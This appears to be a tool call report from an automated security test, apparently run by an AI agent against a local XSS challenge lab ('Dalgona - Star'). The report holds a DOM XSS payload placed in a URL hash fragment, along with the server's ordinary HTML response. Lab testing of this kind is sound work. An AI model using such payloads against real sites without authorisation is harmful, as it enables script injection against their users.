# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_dom_xss_hash_fragment
- **Call ID**: 3EL5KQHaejBSkgC3XB6VR0vuGe5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32787/page#<img src=x onerror=alert('XSS')>
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32787/page#<img src=x onerror=alert('XSS')>)
[info] request packet (174 bytes):
GET /page HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32787 is open
[info] dns: 140ns, connect: 144.276µs, server: 162.857684ms, total: 164.115092ms
[info] response: HTTP/1.0 200 OK (body size: 918)
[info] request packet [size:174] saved to /home/djx/yakit-projects/temp/http-request-3168357275.txt
[info] response packet [size:1073] saved to /home/djx/yakit-projects/temp/http-response-1981383932.txt
[info] response packet (1073 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:09:04 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
``````````

## STDERR

(empty)
